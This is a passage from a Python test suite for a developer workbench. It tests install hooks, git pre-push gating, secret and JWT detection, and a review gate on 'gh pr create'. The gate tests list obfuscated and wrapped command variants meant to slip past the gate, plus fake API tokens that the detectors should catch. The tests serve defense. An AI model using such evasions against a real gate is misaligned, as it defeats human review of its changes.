 for aa in("copytree","swap_after_move","copy2","upsert_write"):am=_run_t([str(REPO/"install.sh")],dict(_env(d),CODEX_HOME=str(d/".codex"),WB_SIMULATE_WRITE_FAIL=aa));assert am.returncode!=0;assert h.read_text()=="# Custom User Skill v1\n";assert(h.stat().st_mode&0o777)==0o640;assert(d/".local/bin"/"wb-status").is_symlink();assert os.readlink(d/".local/bin"/"wb-status")==str(k);assert(d/".codex"/"AGENTS.md").read_text()=="# Custom Codex Preface\n";assert((d/".codex"/"AGENTS.md").stat().st_mode&0o777)==0o600
 _g(c,b,a,"checkout","-q","-b","feat-r4");(b/"lib.rs").write_text("pub fn v() -> i32 { 4 }\n");_g(c,b,a,"commit","-am","feat r4","-q")
 for _p in("gh pr cre'ate' --title t","g'h' p\"r\" cre'ate' --title t",f">{tp/'redir.out'} gh pr create --title t",):l=_run_t([i],a,input=json.dumps({"session_id":"r4-nm","cwd":str(b),"tool_name":"Bash","tool_input":{"command":_p}}));assert "deny" in(l.stdout+l.stderr).lower()or l.returncode==2
 _stub_cdx_ok(tp);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r4-ok","--repo",str(b),"--diff","origin/main...HEAD"],a,capture_output=True);t=_run_t([i],a,input=json.dumps({"session_id":"r4-ok","cwd":str(b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title 'Clean PR' --body \"Zero-cost $0 API review\""}}));assert t.returncode==0 and t.stdout==""
 for _w in('gh pr create "$EXTRA_FLAG" --title t','gh pr create --head "$OTHER_BRANCH" --title t','gh pr create --repo="$OTHER_REPO" --title t','gh pr create $UNQUOTED_ARGS --title t',):m=_run_t([i],a,input=json.dumps({"session_id":"r4-ok","cwd":str(b),"tool_name":"Bash","tool_input":{"command":_w}}));assert "deny" in(m.stdout+m.stderr).lower()or m.returncode==2
 u=_load_script("wbmemory_r4",REPO/"lib"/"wbmemory.py");_run_ok([ad,"add","Parent Repo Secret","--tags","bevy,shader","--body","PARENT_ONLY_MEMORY","--cwd",str(b)],a,capture_output=True);f=b/"nested-unrelated";f.mkdir();(f/".git").write_text("gitdir: /nonexistent/admin/dir\n");assert u.fast_git_common_dir(f)=="";ap=str(tp/".local/share/factorio-workbench/hooks"/"memory-inject.py");_u=_run_t(["python3",ap],a,input=json.dumps({"session_id":"s-nest","cwd":str(f),"prompt":"fix bevy shader"}));assert "PARENT_ONLY_MEMORY" not in _u.stdout;_sh.rmtree(f);n=tp/"sym-primary-repo";(n/".git"/"objects").mkdir(parents=True);v=tp/"ext-HEAD";v.write_text("ref: refs/heads/main\n");(n/".git"/"HEAD").symlink_to(v);assert u.fast_git_common_dir(n)=="";_g(c,b,a,"checkout","-q","main");orig_main_oid=_run_ok([c,"-C",str(b),"rev-parse","origin/main"],a,capture_output=True,text=True).stdout.strip();(b/"lib.rs").write_text("pub fn v() -> i32 { 5 }\n");_g(c,b,a,"commit","-am","ahead commit","-q");ahead_oid=_run_ok([c,"-C",str(b),"rev-parse","HEAD"],a,capture_output=True,text=True).stdout.strip();_g(c,b,a,"replace",ahead_oid,orig_main_oid);w=tp/".local/share/factorio-workbench/state"/"tree-manifests"/"cache.json";w.parent.mkdir(parents=True,exist_ok=True);w.write_text(json.dumps({"ahead_counts":{f"{orig_main_oid}..{ahead_oid}":0}}));ak=_run_t([g],a);assert "main +1 ahead of origin/main" in ak.stdout;o=tp/"jwt-boundary-lab";o.mkdir();jwt_hdr=base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=");jwt_pay=base64.urlsafe_b64encode(b'{"sub":"user","pad":"'+(b"A"*18000)+b'"}').decode().rstrip("=");jwt_sig="S"*43;an=f"{jwt_hdr}.{jwt_pay}.{jwt_sig}".encode("ascii");ab=b"x"*(1024*1024-80)+b" ";(o/"dump.bin").write_bytes(ab+an+b" trailing\n");x=_run_t([j,str(o),str(tp/"vault/Plans"/"jwt-out")],a);assert x.returncode==3 and "jwt" in x.stderr.lower();p=tp/"huge-jwt-lab";p.mkdir();(p/"huge.bin").write_bytes(b"eyJhbGciOiJIUzI1NiJ9."+(b"A"*300_000)+(b"B"*(1024*1024)));y=_run_t([j,str(p),str(tp/"vault/Plans"/"hjwt-out")],a);assert y.returncode==3 and "jwt" in y.stderr.lower();_stub(b/".git/hooks"/"push-to-checkout","#!/bin/sh\necho CUSTOM_PTC\n");z=_run_t([g],a);assert "push-to-checkout" in z.stdout and "--preserve-local-hooks" in z.stdout;aq=_run_t([_s,"install","--repo",str(b),"--preserve-local-hooks"],a)
 assert aq.returncode==0;assert(b/".git/hooks"/"push-to-checkout").is_file();_o=_run_t([g],a);assert "SHADOWED HOOK" not in _o.stdout;_r=_load_script("wbrun_r4",REPO/"bin"/"wb-run");q=_r.extract_selected_adapter_records('SELECTED_ADAPTER: name="llvmpipe (LLVM 19)" device_type=Cpu backend=Vulkan driver=""');assert len(q)==1 and q[0]["driver"]=="" and _r.verify_adapter_records("bevy-lavapipe",q)[0];_k=tp/"deep-tmp";r=_k/"sky-art-lab";r.mkdir(parents=True);(r/"sprite.png").write_bytes(b"\x89PNG\r\n\x1a\n"+b"0"*2048);ac=tp/"vault/Plans"/"art"/"sky-art-lab";assert _rc0([j,str(r),str(ac)],a);_q=_run_t([g,"--deep"],dict(a,WB_TMP_DIR=str(_k),WB_DEEP_LAB_MIN_BYTES="100"));assert "sky-art-lab" not in _q.stdout
def test_round5_codex_convergence(tmp_path:Path):
 a=tmp_path;import sys as _sys;import time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(a);real_git=REAL_GIT;(a/".codex").mkdir(parents=True,exist_ok=True);(a/".codex"/"hooks.json").write_text("{}\n");os.chmod(a/".codex"/"hooks.json",0o600);_inst_ok(env);assert((a/".codex"/"hooks.json").stat().st_mode&0o777)==0o600;t=_lbin(a,"cross-review");e=str(a/".local/share/factorio-workbench/hooks"/"review-gate.sh");u=_lbin(a,"wb-archive-lab");v=_lbin(a,"wb-memory");j=_lbin(a,"wb-status");w=_lbin(a,"wb-run");x=_lbin(a,"wb-git-pre-push");k=a/"origin-r5.git";b=a/"code"/"proj-r5";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(k,env);_run_ok([real_git,"init","-q","-b","main",str(b)],env);_setup_repo_cfg(b,k,env);(b/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(b,env,"init",".");_push_seed(b,env,"main");y="feature\u00a0one";_g(real_git,b,env,"checkout","-q","-b",y);(b/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");_g(real_git,b,env,"commit","-am","nbsp commit","-q");l=_run_t([real_git,"-C",str(b),"push","origin",f"HEAD:refs/heads/main"],env);assert l.returncode!=0 and "cross-review" in l.stderr;z=_load_script("wbverify_r5",REPO/"lib"/"wbverify.py");_n,_=z.evaluate_workbench_pre_push(str(b),b"refs/heads/a bad_oid refs/heads/main "+(b"0"*40)+b"\n",env=env);assert _n!=0;c=a/"custom-hooks-r5";c.mkdir();_stub(c/"pre-push","#!/bin/sh\necho USER_ORIG_HOOK\n");_g(real_git,b,env,"config","--local","core.hooksPath",str(c));_z=_run_t([x,"install","--repo",str(b)],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert _z.returncode!=0;assert(c/"pre-push").is_file()and "USER_ORIG_HOOK" in(c/"pre-push").read_text();assert not(c/"pre-push.wb-chained").exists();m=_run_t([j],env);assert "UNGATED HOOKS" in m.stdout and "wb-git-pre-push install" in m.stdout;slow_git_bin=a/"slow-git-bin";slow_git_bin.mkdir();_stub(slow_git_bin/"git",f"#!/bin/sh\nfor a in \"$@\"; do [ \"$a\" = \"config\" ] && sleep 3; done\nexec {real_git} \"$@\"\n",);t0=time.perf_counter();_t=_run_t([j],dict(env,PATH=f"{slow_git_bin}:{env['PATH']}"));assert _t.returncode==0 and(time.perf_counter()-t0)<1.0;_g(real_git,b,env,"config","--local","--unset","core.hooksPath");d=a/"rb-hook-home";rb_gh=d/"my-global-hooks";rb_gh.mkdir(parents=True);_stub(rb_gh/"pre-push","#!/bin/sh\necho PRE_INSTALL_USER_HOOK\n");(d/".gitconfig").write_text(f"[core]\n\thooksPath = {rb_gh}\n");n=dict(_env(d),CODEX_HOME=str(d/".codex"));assert _rc0([str(REPO/"install.sh")],n);_stub(rb_gh/"pre-push","#!/bin/sh\necho CONCURRENT_POST_INSTALL_HOOK\n")
 assert _run_c([str(REPO/"install.sh"),"check"],dict(n,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert "CONCURRENT_POST_INSTALL_HOOK" in(rb_gh/"pre-push").read_text();assert(rb_gh/"pre-push.wb-chained").is_file()and "PRE_INSTALL_USER_HOOK" in(rb_gh/"pre-push.wb-chained").read_text()
 for _x in("exec gh pr create --title t","bash -c 'gh pr create --title t'"):f=_run_t([e],env,input=json.dumps({"session_id":"r5-w","cwd":str(b),"tool_name":"Bash","tool_input":{"command":_x}}));assert "deny" in(f.stdout+f.stderr).lower()or f.returncode==2
 _stub_cdx_ok(a);_run_ok([t,"--reviewer","codex","--kind","code","--goal","r5-ok","--repo",str(b),"--diff","origin/main...HEAD"],env,capture_output=True);g=_run_t([e],env,input=json.dumps({"session_id":"r5-ok","cwd":str(b),"tool_name":"Bash","tool_input":{"command":"gh pr create --title $TITLE --body ok"}}));assert "deny" in(g.stdout+g.stderr).lower()or g.returncode==2;o=_run_t([e],env,input=json.dumps({"session_id":"r5-ok","cwd":str(b),"tool_name":"Bash","tool_input":{"command":'gh pr create --title "$TITLE" --body "ok"'}}));assert o.returncode==0 and o.stdout=="";h=a/"bt-linear-lab";h.mkdir();(h/"blob.bin").write_bytes(b"prefix eyJ"+(b"A"*220_000)+b" \n");ad=_run_t([u,"--dry-run",str(h),str(a/"vault/Plans"/"bt-out")],env,timeout=3);assert ad.returncode==0;enc_code=a/"enc-code";(enc_code/"plain-notes").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(enc_code)],env);i=a/"enc-claude";p="".join(ch if ch.isalnum()else "-" for ch in str((enc_code/"plain-notes").resolve()));(i/p/"memory").mkdir(parents=True);(i/p/"memory"/"n.md").write_text("---\nname: N\ntype: feedback\n---\nb\n");q=_run_t([v,"import","--preview","--claude-dir",str(i),"--code-dir",str(enc_code)],env);assert q.returncode==0 and "no matching legacy memory files found" in q.stdout;assert "--diff main...HEAD" not in(REPO/"skills"/"cross-review"/"SKILL.md").read_text();r=a/"panic-bevy";_stub(r,NL.join(["#!/usr/bin/env python3","import sys","print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","for i in range(180): print(f'FRAME_{i} 1.25 ms')","print(\"thread 'main' panicked at crates/app/src/main.rs:88:5:\\nindex out of bounds\")","sys.exit(101)","",]),);s=_run_t([w,"bevy-lavapipe","--",str(r)],env);assert s.returncode==101 and "panicked at crates/app/src/main.rs:88:5" in s.stdout
def test_round6_codex_final_gate(tmp_path):
 b=tmp_path;import hashlib;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 env=_ec(b);c=REAL_GIT;_inst_ok(env);p=_lbin(b,'cross-review');i=str(b/'.local/share/factorio-workbench/hooks'/'review-gate.sh');w=_lbin(b,'wb-archive-lab');x=_lbin(b,'wb-status');y=_lbin(b,'wb-run');z=_lbin(b,'wb-rm-worktree');_j=_lbin(b,'wb-git-pre-push');j=_load_script('wbverify_r6',REPO/'lib'/'wbverify.py');k=b/'mg-rb-home';l=dict(_env(k),CODEX_HOME=str(k/'.codex'));assert _rc0([str(REPO/'install.sh')],l);f=k/'.local/share/factorio-workbench'/'git-hooks';_stub(f/'pre-push','#!/bin/sh\necho USER_MANAGED_DIR_ORIG\n');assert _rc0([str(REPO/'install.sh')],l);assert(f/'pre-push.wb-chained').is_file();_stub(f/'pre-push','#!/bin/sh\necho USER_CONCURRENT_EDIT_IN_GDIR\n');assert _run_c([str(REPO/'install.sh'),'check'],dict(l,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;assert 'USER_CONCURRENT_EDIT_IN_GDIR' in(f/'pre-push').read_text();assert(f/'pre-push.wb-chained').is_file()and 'USER_MANAGED_DIR_ORIG' in(f/'pre-push.wb-chained').read_text();q=b/'origin-r6.git';a=b/'code'/'proj-r6';a.parent.mkdir(parents=True,exist_ok=True);_init_bare(q,env);_run_ok([c,'init','-q','-b','main',str(a)],env);_setup_repo_cfg(a,q,env);(a/'SHA256SUMS').write_text('a'*64+'  missing.bin\n');_gac(a,env,'bad sums','SHA256SUMS');_v=_run_t([c,'-C',str(a),'push','origin','main'],dict(env,VAULT_DIR=str(a),REVIEW_SKIP='spoof'));assert _v.returncode!=0;assert j.evaluate_workbench_pre_push(str(a),b'refs/heads/m '+b'a'*45+b' refs/heads/main '+b'0'*45+b'\n',env=env)[0]!=0;(a/'SHA256SUMS').unlink();(a/'lib.rs').write_text('pub fn x() {}\n');_g(c,a,env,'add','-A');_g(c,a,env,'commit','-q','--amend','-m','clean init');_push_seed(a,env,'main');_g(c,a,env,'checkout','-q','-b','develop');(a/'dev.rs').write_text('pub fn d() {}\n');_gac(a,env,'dev','dev.rs');_push_seed(a,env,'develop');_g(c,a,env,'checkout','-q','-b','feat-r6','main');(a/'lib.rs').write_text('pub fn x() { let _ = 2; }\n');_g(c,a,env,'commit','-am','feat','-q')
 for m in('timeout 30 gh pr create --title t','sudo -u nobody gh pr create --title t','env -C /tmp gh pr create --title t'):d=_run_t([i],env,input=json.dumps({'session_id':'s6','cwd':str(a),'tool_name':'Bash','tool_input':{'command':m}}));assert 'deny' in(d.stdout+d.stderr).lower()or d.returncode==2
 _stub_cdx_ok(b);_run_ok([p,'--reviewer','codex','--kind','code','--goal','r6','--repo',str(a),'--diff','origin/main...HEAD'],env,capture_output=True)
 for m in('timeout 30 gh pr create --base main --title t','sudo -u nobody gh pr create --base main --title t'):e=_run_t([i],env,input=json.dumps({'session_id':'s6','cwd':str(a),'tool_name':'Bash','tool_input':{'command':m}}));assert 'deny' in(e.stdout+e.stderr).lower()or e.returncode==2
 n=_run_t([i],env,input=json.dumps({'session_id':'s6','cwd':str(a),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert 'deny' in(n.stdout+n.stderr).lower()or n.returncode==2;r=_run_t([i],env,input=json.dumps({'session_id':'s6','cwd':str(a),'tool_name':'Bash','tool_input':{'command':'gh pr create --base main --title t'}}));assert r.returncode==0 and r.stdout=='';_o=j.resolve_effective_hooks_dir(a);ab=_run_t([_j,'install','--repo',str(a),'--preserve-local-hooks'],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL='1'));assert ab.returncode!=0 and j.resolve_effective_hooks_dir(a)==_o;inc_hd=b/'inc-hooks';inc_hd.mkdir();_stub(inc_hd/'pre-push','# factorio-workbench-managed-pre-push-v1\nexit 0\n');os.chmod(inc_hd/'pre-push',420);s=b/'extra.gitconfig';s.write_text(f'[core]\n\thooksPath = {inc_hd}\n');_g(c,a,env,'config','--local','include.path',str(s));_y=_run_t([x],env);assert 'UNGATED HOOKS' in _y.stdout;_g(c,a,env,'config','--local','--unset','include.path');t=b/'sha256-origin.git';g=b/'sha256-repo';_run_ok([c,'init','--bare','-q','--object-format=sha256','-b','main',str(t)],env);_run_ok([c,'init','-q','--object-format=sha256','-b','main',str(g)],env);_setup_repo_cfg(g,t,env);(g/'main.rs').write_text('fn main() {}\n');_gac(g,env,'sha256 root','.');assert _rc0([p,'--reviewer','codex','--kind','code','--goal','s256','--repo',str(g),'--diff','auto'],env);assert _rc0([c,'-C',str(g),'push','-q','-u','origin','main'],env);o=b/'highbit-lab';o.mkdir();(o/'tex.bin').write_bytes(b'\xffghp_'+b'A'*36+b'\xff');assert _run_c([w,str(o),str(b/'vault/Plans'/'hb')],env).returncode==3;_g(c,a,env,'checkout','-q','main');(a/'.gitignore').write_text('release/\n');_gac(a,env,'ignore release','.gitignore');_g(c,str(a),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');h=b/'wt-exec';_g(c,a,env,'worktree','add','-q','-b','exec-br',str(h),'main');(h/'release').mkdir();(h/'release'/'game-bin').write_bytes(b'\x7fELF_FAKE_BIN');os.chmod(h/'release'/'game-bin',493);u=b/'pres-exec-out';assert _rc0([z,str(h),'--preserve-dist',str(u)],env);assert(u/'release'/'game-bin').stat().st_mode&511==493;v=b/'early-crash';_stub(v,"#!/bin/sh\necho 'startup panic before wgpu init' >&2\nexit 101\n");ac=_run_t([y,'bevy-lavapipe','--',str(v)],env);assert ac.returncode==101
def test_round7_codex_zero_gaps(tmp_path:Path):
 b=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(b);c=REAL_GIT;_inst_ok(env);p=_lbin(b,"cross-review");h=str(b/".local/share/factorio-workbench/hooks"/"review-gate.sh");q=_lbin(b,"wb-memory");s=_lbin(b,"wb-status");t=_lbin(b,"wb-rm-worktree");j=b/"origin-r7.git";a=b/"code"/"proj-r7";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(j,env);_run_ok([c,"init","-q","-b","main",str(a)],env);_setup_repo_cfg(a,j,env);(a/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(a,env,"init",".");_push_seed(a,env,"main")
 for _y in("if true; then gh pr create --title t; fi","{ gh pr create --title t; }","! gh pr create --title t",):k=_run_t([h],env,input=json.dumps({"session_id":"s7","cwd":str(a),"tool_name":"Bash","tool_input":{"command":_y}}));assert "deny" in(k.stdout+k.stderr).lower()or k.returncode==2
 l=b/"uninst-hook-home";d=dict(_env(l),CODEX_HOME=str(l/".codex"));assert _rc0([str(REPO/"install.sh")],d);aj=l/".local/share/factorio-workbench"/"git-hooks";_stub(aj/"pre-push","#!/bin/sh\necho USER_RESTORED_PP\n");assert _rc0([str(REPO/"install.sh")],d);assert _rc0([str(REPO/"install.sh"),"uninstall"],d);f=b/"u-repo";_run_ok([c,"init","-q","-b","main",str(f)],d);_g(c,f,d,"config","user.email","t@e.c");_g(c,f,d,"config","user.name","T");pc_ran=b/"pre-commit-ran";_stub(f/".git/hooks"/"pre-commit",f"#!/bin/sh\necho ok > {str(pc_ran)!r}\n");_g(c,f,d,"commit","--allow-empty","-q","-m","t");assert pc_ran.is_file();u=b/"upstream-r7.git";_run_ok([c,"clone","--bare","-q",str(j),str(u)],env);_g(c,a,env,"remote","add","upstream",str(u));_g(c,a,env,"fetch","-q","upstream");_g(c,a,env,"checkout","-q","main");(a/"fork_unrev.rs").write_text("pub fn f() {}\n");_gac(a,env,"fork main advance F","fork_unrev.rs");_g(c,str(a),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(c,a,env,"checkout","-q","-b","fork-feat","origin/main");(a/"lib.rs").write_text("pub fn v() -> i32 { 7 }\n");_g(c,a,env,"commit","-am","fork feat C","-q");_stub_cdx_ok(b);_run_ok([p,"--reviewer","codex","--kind","code","--goal","fork","--repo",str(a),"--diff","origin/main...HEAD"],env,capture_output=True);m=_run_t([h],env,input=json.dumps({"session_id":"s7","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in(m.stdout+m.stderr).lower()or m.returncode==2;_g(c,a,env,"config","remote.upstream.gh-resolved","base");n=_run_t([h],env,input=json.dumps({"session_id":"s7","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in(n.stdout+n.stderr).lower()or n.returncode==2;_run_ok([p,"--reviewer","codex","--kind","code","--goal","fork-up","--repo",str(a),"--diff","upstream/main...HEAD"],env,capture_output=True);v=_run_t([h],env,input=json.dumps({"session_id":"s7","cwd":str(a),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert v.returncode==0 and v.stdout=="";_g(c,a,env,"config","--unset","remote.upstream.gh-resolved");_g(c,a,env,"remote","remove","upstream");ae=_load_script("cr_r7",REPO/"bin"/"cross-review");(a/".gitattributes").write_text("*.dat diff=constconv\n");(a/"payload.dat").write_text("REAL_V1\n");_gac(a,env,"v1 dat",".gitattributes","payload.dat");(a/"payload.dat").write_text("REAL_SECRET_DELTA_V2\n");_g(c,a,env,"commit","-am","v2 dat","-q");_g(c,a,env,"config","diff.constconv.textconv","echo CONSTANT")
 ak,af=ae.read_diff(str(a),"HEAD~1..HEAD");assert "REAL_SECRET_DELTA_V2" in af;w=b/".local/share/factorio-workbench"/"git-hooks"/"pre-push";os.chmod(w,0o644);ag=_run_t([s],env);os.chmod(w,0o755);assert "UNGATED" in ag.stdout;_g(c,a,env,"checkout","-q","main");(a/".gitignore").write_text("release/\n");_gac(a,env,"ign",".gitignore");(a/"release").mkdir();(a/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(a/"release"/"app",0o644);e=b/"wt-mode";_g(c,a,env,"worktree","add","-q","-b","mode-br",str(e),"main");(e/"release").mkdir();(e/"release"/"app").write_bytes(b"\x7fELF_SAME_BYTES");os.chmod(e/"release"/"app",0o755);assert _run_c([t,str(e)],env).returncode==2;x=b/"pres-mode-out";assert _rc0([t,str(e),"--preserve-dist",str(x)],env);assert((x/"release"/"app").stat().st_mode&0o777)==0o755;ah="ghp_"+("B"*36);ai="sk-ant-api03-"+("C"*28);assert _run_c([q,"add","T1","--tags",ah,"--body","ok","--cwd",str(a)],env).returncode==3;assert _run_c([q,"add","T2","--triggers",ai,"--body","ok","--cwd",str(a)],env).returncode==3;i=b/"tx-bind-home";o=dict(_env(i),CODEX_HOME=str(i/".codex"),WB_INSTALL_TX_ID="tx-bind-8");assert _rc0([str(REPO/"install.sh")],o);g=b/"other-checkout";g.mkdir()
 for y in("install.sh","install.py","config.example.json","AGENTS.md"):(g/y).write_bytes((REPO/y).read_bytes())
 os.chmod(g/"install.sh",0o755);(g/"lib").symlink_to(REPO/"lib");_m=_run_t([str(g/"install.sh"),"check"],dict(o,WB_SIMULATE_CHECK_FAIL="1"));assert _m.returncode!=0;assert(i/".local/bin"/"wb-run").is_file();_q=_run_t([str(REPO/"install.sh"),"check"],dict(o,WB_SIMULATE_CHECK_FAIL="1"));assert _q.returncode!=0;assert not(i/".local/bin"/"wb-run").exists();z=_load_script("wbrun_r7",REPO/"bin"/"wb-run");_v=b/"big-line.log";_v.write_text(("X"*50_000)+"\n");_n=list(z._iter_log_lines(str(_v)));assert len(_n)==1 and len(_n[0])<=9000;_x=z.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan']*200);assert len(_x)==1;slow_orca_d=b/"slow-orca";slow_orca_d.mkdir();_stub(slow_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\nsleep 2\n",);_l=_run_t([s],dict(env,PATH=f"{slow_orca_d}:{env['PATH']}"));assert _l.returncode==0 and "deferred" in _l.stdout.lower()
def test_round8_codex_final_convergence(tmp_path:Path):
 a=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(a);b=REAL_GIT;_inst_ok(env);q=_lbin(a,"cross-review");k=str(a/".local/share/factorio-workbench/hooks"/"review-gate.sh");_w=_lbin(a,"wb-archive-lab");r=_lbin(a,"wb-memory");s=_lbin(a,"wb-status");t=_lbin(a,"wt");l=_lbin(a,"wb-git-pre-push");f=_load_script("wbverify_r8",REPO/"lib"/"wbverify.py");u=_load_script("cr_r8",REPO/"bin"/"cross-review");m=a/"origin-r8.git";repo=a/"code"/"proj-r8";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(m,env);_run_ok([b,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,m,env);(repo/".gitattributes").write_text("*.rs -diff\n");(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");(repo/"lib.rs").write_text("pub fn hidden_change() -> i32 { 42 }\n");_g(b,repo,env,"commit","-am","rs change","-q");aa,v=u.read_diff(str(repo),"origin/main...HEAD");assert "hidden_change" in v;(repo/"lib.rs").write_bytes(b"pub fn nul_trick() {}\x00\n");_g(b,repo,env,"commit","-am","nul rs","-q");_stub_cdx_ok(a);_run_ok([q,"--reviewer","codex","--kind","code","--goal","nul","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert _run_c([b,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(b,repo,env,"reset","--hard","origin/main")
 for w in('action=create; gh pr "$action" --title t','gh "$topic" create --title t','gh pr $ACTION --title t',):g=_run_t([k],env,input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":w}}));assert "deny" in(g.stdout+g.stderr).lower()or g.returncode==2
 _g(b,repo,env,"checkout","-q","-b","develop");_push_seed(repo,env,"develop");_g(b,repo,env,"checkout","-q","-b","feat-dev","develop");(repo/"lib.rs").write_text("pub fn d() {}\n");_g(b,repo,env,"commit","-am","dev feat","-q");n=_run_t([k],env,input=json.dumps({"session_id":"s8","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base develop --title t"}}));assert "origin/develop...HEAD" in(n.stdout+n.stderr);x=os.path.realpath(f.resolve_effective_hooks_dir(repo));assert _rc0([l,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert os.path.realpath(f.resolve_effective_hooks_dir(repo))==os.path.realpath(repo/".git/hooks");assert _rc0([l,"uninstall","--repo",str(repo)],env);assert os.path.realpath(f.resolve_effective_hooks_dir(repo))==x;d=a/"preimage-home";d.mkdir();(d/".gitconfig").write_text("[user]\n\tname = Orig\n");pi_bin=a/"pi-bin";pi_bin.mkdir();_stub(pi_bin/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    gc = Path(os.environ['HOME']) / '.gitconfig'","    gc.write_text(gc.read_text(encoding='utf-8') + '[alias]\\n\\tco = checkout\\n', encoding='utf-8')","sys.exit(0)","",]),);y=_run_t([str(REPO/"install.sh")],dict(_env(d),CODEX_HOME=str(d/".codex"),PATH=f"{pi_bin}:{env['PATH']}"));assert y.returncode!=0;assert "co = checkout" in(d/".gitconfig").read_text();assert "hooksPath" not in(d/".gitconfig").read_text();z=_load_script("arch_r8",REPO/"bin"/"wb-archive-lab");mut_lab=a/"inplace-mut-lab";mut_lab.mkdir();(mut_lab/"doc.txt").write_text("PASS_ONE_BYTES\n");o=a/"vault/Plans"/"mut-out";p=os.environ.get("VAULT_DIR");os.environ["VAULT_DIR"]=str(a/"vault")
 try:_v=z.main([str(mut_lab),str(o)],_after_scan_hook=lambda:open(mut_lab/"doc.txt","ab").write(b"INPLACE_APPEND\n"),)
 finally:
  if p is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=p
 assert _v==2 and not o.exists();_g(b,repo,env,"checkout","-q","main");_run_ok([t,"create",str(repo),"wt-merged-r8"],env,capture_output=True);bad_orca_d=a/"bad-orca";bad_orca_d.mkdir();_stub(bad_orca_d/"orca","#!/bin/sh\nif [ \"$1\" = \"--help\" ] || [ \"$1\" = \"--version\" ]; then echo 'orca worktree 1.0'; exit 0; fi\necho 'NOT_JSON' ; exit 1\n",);h=_run_t([s],dict(env,PATH=f"{bad_orca_d}:{env['PATH']}"));assert h.returncode==0 and "1 merged" in h.stdout and "orca query" in h.stdout.lower();sec_tok="ghp_"+("D"*36);e=a/"sec-fn-claude";i="".join(c if c.isalnum()else "-" for c in str(repo.resolve()));(e/i/"memory").mkdir(parents=True);(e/i/"s.jsonl").write_text(json.dumps({"cwd":str(repo.resolve())})+"\n");(e/i/"memory"/f"note_{sec_tok}.md").write_text("Clean body\n");j=_run_t([r,"import","--preview","--claude-dir",str(e)],env);assert j.returncode==0 and "skip-secret" in j.stdout and sec_tok not in j.stdout
def test_round9_codex_zero_issues(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 assert "WB_TEST_MUTATE_AFTER_SCAN" not in(REPO/"bin"/"wb-archive-lab").read_text();env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tp,"cross-review");rg_sh=str(tp/".local/share/factorio-workbench/hooks"/"review-gate.sh");wbs_bin=_lbin(tp,"wb-status");rm_wt_bin=_lbin(tp,"wb-rm-worktree");pre_push_bin=_lbin(tp,"wb-git-pre-push");cr_mod=_load_script("cr_r9",REPO/"bin"/"cross-review");inst_mod=_load_script("inst_r9",REPO/"install.py");wbverify_mod=_load_script("wbverify_r9",REPO/"lib"/"wbverify.py");bare=tp/"origin-r9.git";repo=tp/"code"/"proj-r9";(repo/"sub").mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"root.rs").write_text("pub fn r() -> i32 { 1 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","diff.relative","true");(repo/"root.rs").write_text("pub fn r_outside_sub() -> i32 { 99 }\n");(repo/"sub"/"inner.rs").write_text("pub fn i_inside_sub() -> i32 { 88 }\n");_g(real_git,repo,env,"commit","-am","both","-q");_l9,body9=cr_mod.read_diff(str(repo/"sub"),"origin/main...HEAD");assert "r_outside_sub" in body9 and "i_inside_sub" in 